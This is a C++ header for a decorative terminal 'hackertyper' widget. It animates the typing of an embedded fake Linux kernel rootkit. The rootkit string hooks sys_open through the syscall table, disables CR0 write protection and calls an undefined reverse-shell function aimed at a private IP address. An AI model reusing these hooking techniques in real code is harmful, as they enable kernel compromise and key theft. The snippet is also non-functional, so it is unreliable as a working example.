#pragma once
#include <ftxui/component/component.hpp>
#include <ftxui/dom/elements.hpp>
extern bool g_show_headers;
extern bool g_single_mode;
#include <ftxui/screen/terminal.hpp>
#include <random>
#include <memory>
#include <string>
#include <vector>
#include <chrono>
#include <cctype>

namespace {
    inline ftxui::Element hackertyper_colorize(std::string line, bool cursor_on, bool is_last_line, int max_width) {
        // Prevent FTXUI hbox internal truncation by pre-truncating the line to fit the widget width
        if (static_cast<int>(line.size()) > max_width) {
            line = line.substr(0, max_width);
        }
        
        if (line.empty()) {
            return ftxui::text(is_last_line && cursor_on ? "█" : "") | ftxui::color(ftxui::Color::GreenLight);
        }
        
        // Comments
        if (line.size() >= 2 && line[0] == '/' && line[1] == '/') {
            std::string t = line;
            if (is_last_line && cursor_on) t += "█";
            return ftxui::text(t) | ftxui::color(ftxui::Color::GrayLight);
        }
        
        // Preprocessor
        if (line[0] == '#') {
            std::string t = line;
            if (is_last_line && cursor_on) t += "█";
            return ftxui::text(t) | ftxui::color(ftxui::Color::GreenLight) | ftxui::bold;
        }
        
        ftxui::Elements res;
        std::string current_word;
        
        auto flush_word = [&]() {
            if (current_word.empty()) return;
            
            ftxui::Color col = ftxui::Color::Green;
            bool bold = false;
            
            // Hacker pseudo-syntax highlighting (Monochromatic Green/White aesthetic)
            if (current_word == "unsigned" || current_word == "long" || current_word == "int" || 
                current_word == "void" || current_word == "char" || current_word == "static" || 
                current_word == "inline" || current_word == "const" || current_word == "struct" ||
                current_word == "if" || current_word == "else" || current_word == "return") {
                col = ftxui::Color::GreenLight;
                bold = true;
            } else if (current_word == "MODULE_LICENSE" || current_word == "MODULE_AUTHOR" || 
                       current_word == "MODULE_DESCRIPTION" || current_word == "printk" ||
                       current_word == "kmalloc" || current_word == "kfree" || current_word == "copy_from_user" ||
                       current_word == "strstr" || current_word == "trigger_reverse_shell") {
                col = ftxui::Color::White;
                bold = true;
            }
            
            auto el = ftxui::text(current_word) | ftxui::color(col);
            if (bold) el = el | ftxui::bold;
            res.push_back(el);
            
            current_word.clear();
        };
        
        bool in_string = false;
        std::string str_buf;
        
        for (size_t i = 0; i < line.size(); ++i) {
            char c = line[i];
            
            if (in_string) {
                str_buf += c;
                if (c == '"') {
                    res.push_back(ftxui::text(str_buf) | ftxui::color(ftxui::Color::White) | ftxui::bold);
                    str_buf.clear();
                    in_string = false;
                }
            } else if (c == '"') {
                flush_word();
                in_string = true;
                str_buf += c;
            } else if (std::isalnum(c) || c == '_') {
                current_word += c;
            } else {
                flush_word();
                std::string sym(1, c);
                res.push_back(ftxui::text(sym) | ftxui::color(ftxui::Color::Green));
            }
        }
        
        flush_word();
        if (in_string) {
            res.push_back(ftxui::text(str_buf) | ftxui::color(ftxui::Color::White) | ftxui::bold);
        }
        
        if (is_last_line && cursor_on) {
            res.push_back(ftxui::text("█") | ftxui::color(ftxui::Color::GreenLight));
        }
        
        return ftxui::hbox(res);
    }
}

struct HackerState {
    std::string code = 
        "// INITIATING KERNEL ROOTKIT INJECTION...\n"
        "#include <linux/module.h>\n"
        "#include <linux/kernel.h>\n"
        "#include <linux/init.h>\n"
        "#include <linux/syscalls.h>\n"
        "#include <linux/kallsyms.h>\n"
        "#include <linux/sched.h>\n"
        "#include <asm/uaccess.h>\n"
        "#include <asm/unistd.h>\n"
        "\n"
        "MODULE_LICENSE(\"GPL\");\n"
        "MODULE_AUTHOR(\"AcidBurn\");\n"
        "MODULE_DESCRIPTION(\"Gibson Mainframe Rootkit v2.1.4\");\n"
        "\n"
        "unsigned long **sys_call_table;\n"
        "unsigned long original_cr0;\n"
        "\n"
        "asmlinkage long (*original_sys_open)(const char __user *filename, int flags, umode_t mode);\n"
        "\n"
        "asmlinkage long hacked_sys_open(const char __user *filename, int flags, umode_t mode) {\n"
        "    char *kbuf = kmalloc(256, GFP_KERNEL);\n"
        "    copy_from_user(kbuf, filename, 255);\n"
        "    \n"
        "    if (strstr(kbuf, \"gibson_master_key.pem\")) {\n"
        "        printk(KERN_ALERT \"INTERCEPTED KEY ACCESS: %s\\n\", kbuf);\n"
        "        // Exfiltrate to side-channel\n"
        "        trigger_reverse_shell(\"192.168.1.10\", 4444);\n"
        "    }\n"
        "    kfree(kbuf);\n"
        "    return original_sys_open(filename, flags, mode);\n"
        "}\n"
        "\n"
        "static inline void write_cr0_forced(unsigned long val) {\n"
        "    unsigned long __force_order;\n"
        "    asm volatile(\"mov %0,%%cr0\" : \"+r\"(val), \"+m\"(__force_order));\n"
        "}\n"
        "\n"
        "static inline void unprotect_memory(void) {\n"
        "    write_cr0_forced(original_cr0 & ~0x00010000);\n"
        "}\n"
        "\n"
        "static inline void protect_memory(void) {\n"
        "    write_cr0_forced(original_cr0 | 0x00010000);\n"
        "}\n"
        "\n"
        "static int __init rootkit_init(void) {\n"
        "    printk(KERN_INFO \"Injecting payload into kernel space...\\n\");\n"
        "    sys_call_table = (unsigned long **)kallsyms_lookup_name(\"sys_call_table\");\n"
        "    \n"
        "    if (!sys_call_table) {\n"
        "        printk(KERN_ERR \"Failed to locate syscall table.\\n\");\n"
        "        return -1;\n"
        "    }\n"
        "    \n"
        "    original_cr0 = read_cr0();\n"
        "    unprotect_memory();\n"
        "    \n"
        "    original_sys_open = (void *)sys_call_table[__NR_open];\n"
        "    sys_call_table[__NR_open] = (unsigned long *)hacked_sys_open;\n"
        "    \n"
        "    protect_memory();\n"
        "    \n"
        "    printk(KERN_INFO \"Rootkit successfully installed. Monitoring FS hooks.\\n\");\n"
        "    return 0;\n"
        "}\n"
        "\n"
        "static void __exit rootkit_exit(void) {\n"
        "    unprotect_memory();\n"
        "    sys_call_table[__NR_open] = (unsigned long *)original_sys_open;\n"
        "    protect_memory();\n"
        "    printk(KERN_INFO \"Payload removed. Traces wiped.\\n\");\n"
        "}\n"
        "\n"
        "module_init(rootkit_init);\n"
        "module_exit(rootkit_exit);\n"
        "\n"
        "// INITIATING COMPILE SEQUENCE...\n"
        "// gcc -O2 -fPIC -shared -o payload.ko exploit.c\n"
        "// INJECTING MODULE...\n"
        "// insmod payload.ko\n"
        "// BYPASSING SECURE BOOT... [OK]\n"
        "// ELEVATING PRIVILEGES... [OK]\n"
        "// ROOT SHELL OBTAINED.\n";
        
    size_t pos = 0;
    std::vector<std::string> lines;
    std::chrono::steady_clock::time_point last_update = std::chrono::steady_clock::now();
    std::mt19937 gen;
    int pause_ticks = 0;
    
    HackerState() : gen(std::random_device{}()) { 
        lines.push_back(""); 
    }
};

inline ftxui::Component create_hackertyper_widget() {
    auto state = std::make_shared<HackerState>();
    return ftxui::Renderer([state] {
        auto now = std::chrono::steady_clock::now();
        if (now - state->last_update > std::chrono::milliseconds(30)) {
            state->last_update = now;
            
            if (state->pause_ticks > 0) {
                state->pause_ticks--;
            } else {
                int burst = 3 + (state->gen() % 25); // type fast
                for(int i=0; i<burst; ++i) {
                    if (state->pos >= state->code.size()) {
                        state->pos = 0;
                        state->lines.clear();
                        state->lines.push_back("");
                        state->pause_ticks = 50; // Pause at end of payload
                        break;
                    }
                    
                    char c = state->code[state->pos++];
                    if (c == '\n') {
                        state->lines.push_back("");
                        int h = (g_single_mode ? ftxui::Terminal::Size().dimy : (ftxui::Terminal::Size().dimy / 2)) - 3;
                        if (h < 5) h = 5;
                        if (state->lines.size() > static_cast<size_t>(h)) {
                            state->lines.erase(state->lines.begin());
                        }
                        
                        if (state->gen() % 10 == 0) {
                            state->pause_ticks = 10 + (state->gen() % 30); // Random pauses
                            break;
                        }
                    } else {
                        state->lines.back() += c;
                    }
                }
            }
        }
        
        ftxui::Elements dom;
        bool cursor_on = (std::chrono::duration_cast<std::chrono::milliseconds>(now.time_since_epoch()).count() / 300) % 2 == 0;
        int max_width = (g_single_mode ? ftxui::Terminal::Size().dimx : (ftxui::Terminal::Size().dimx / 2)) - 4; // approximate box width in grid
        if (max_width < 10) max_width = 10;
        
        for (size_t i = 0; i < state->lines.size(); ++i) {
            dom.push_back(hackertyper_colorize(state->lines[i], cursor_on, i == state->lines.size() - 1, max_width));
        }
        return (g_show_headers ? ftxui::window(ftxui::text(" hackertyper "), ftxui::vbox(dom)) : ftxui::border(ftxui::vbox(dom))) | ftxui::flex;
    });
}
